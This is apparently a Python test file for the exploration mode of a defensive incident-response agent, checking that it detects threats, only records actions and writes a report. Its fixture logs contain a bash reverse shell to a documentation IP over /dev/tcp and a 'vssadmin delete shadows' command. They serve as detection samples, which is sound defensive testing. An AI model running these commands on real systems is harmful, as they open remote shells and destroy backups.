"""Offline tests for exploration mode (no range calls, no model calls)."""

import json
import pathlib
import tempfile
import unittest

import test_agent  # noqa: F401  (stubs starter_kit and silences the agent's log and sleep)
from test_agent import DEFAULT_HOSTS, PS, FakeRange

import explore

ACTIONS = ("isolate", "block_ioc", "sinkhole", "kill_process", "remove_persistence",
           "disable_account", "reset_credentials", "shutdown_all", "declare", "reset", "start_attack")


def outbound(host, pid, ip, ts):
    return {"host": host, "event_id": 3, "image": "C:\\Users\\Public\\svchost.exe", "process_id": pid,
            "destination_ip": ip, "destination_port": 443, "source_ip": "10.0.0.1",
            "user": "alice", "timestamp": ts, "_id": "%s-%s" % (host, ts)}


class ExploreTest(unittest.TestCase):
    def setUp(self):
        self.out = tempfile.mkdtemp()

    def make(self, picks=(1,), tables=None, hosts=None):
        fake = FakeRange(hosts=hosts, tables=tables)
        x = explore.Explorer(fake, self.out)
        asked = []
        x.ask = lambda text: asked.append(text) or {"options": list(picks), "why": "test"}
        x.inventory()
        return x, fake, asked

    def kinds(self, x, kind):
        return [e for e in x.events if e["kind"] == kind]

    def test_detects_without_acting_and_keeps_watching(self):
        x, fake, asked = self.make()
        x.feed("sysmon", [outbound("pc-one", 31, "203.0.113.5", "2026-01-01T10:00:00Z")])
        x.decide()
        x.decide()
        self.assertEqual(len(asked), 1, "unchanged case must not be asked about again")
        self.assertEqual([e["host"] for e in self.kinds(x, "detected")], ["PC1"])
        self.assertEqual(x.done, {})
        self.assertFalse(x.cases["PC1"].isolated)

        # A later stage on the same machine is still seen and re-judged
        x.feed("sysmon", [{"host": "pc-one", "event_id": 1, "image": PS, "parent_image": PS, "process_id": 40,
                           "command_line": "vssadmin delete shadows", "user": "alice",
                           "timestamp": "2026-01-01T10:05:00Z"}])
        x.decide()
        self.assertEqual(len(asked), 2)
        self.assertIn("command", [e["sign"] for e in self.kinds(x, "sign")])

    def test_every_action_is_blocked_at_the_client(self):
        x, fake, _ = self.make()
        for name in ACTIONS:
            with self.assertRaises(PermissionError):
                getattr(x.c, name)

    def test_direct_action_paths_only_record(self):
        hosts = [dict(h, encrypted=h["id"] == "PC6") for h in DEFAULT_HOSTS]
        x, _, asked = self.make(hosts=hosts)
        x.backdoors["mallory"] = "mallory created by alice on dc-one"
        x.handle_ransomware()
        x.decide()
        x.decide()
        self.assertEqual(x.done, {})
        self.assertEqual({e["action"] for e in self.kinds(x, "would_do")}, {"isolate", "disable_account"})
        self.assertEqual(len(asked), 2, "ransomware and the account are each asked about once")
        self.assertEqual([e["host"] for e in self.kinds(x, "encrypted")], ["PC6"])

    def test_run_writes_report_and_raw_rows(self):
        tables = {"sysmon": [outbound("pc-one", 31, "203.0.113.5", "2026-01-01T10:00:00Z")],
                  "linux": [{"host": "linux-one", "command": "bash -i >& /dev/tcp/203.0.113.9/4444",
                             "timestamp": "2026-01-01T10:02:00Z", "_id": "l1"}]}
        x, _, _ = self.make(tables=tables)
        x.run(interval=0.0, iterations=2)
        out = pathlib.Path(self.out)
        report = (out / "report.md").read_text()
        self.assertIn("linux_revshell", report)
        self.assertLess(report.index("| PC1 |"), report.index("| LNX01 |"), "timeline is in log-time order")
        rows = [json.loads(line) for line in (out / "rows.jsonl").read_text().splitlines()]
        self.assertEqual(sorted(r["source"] for r in rows), ["linux", "sysmon"])
        self.assertEqual(x.done, {})


if __name__ == "__main__":
    unittest.main()
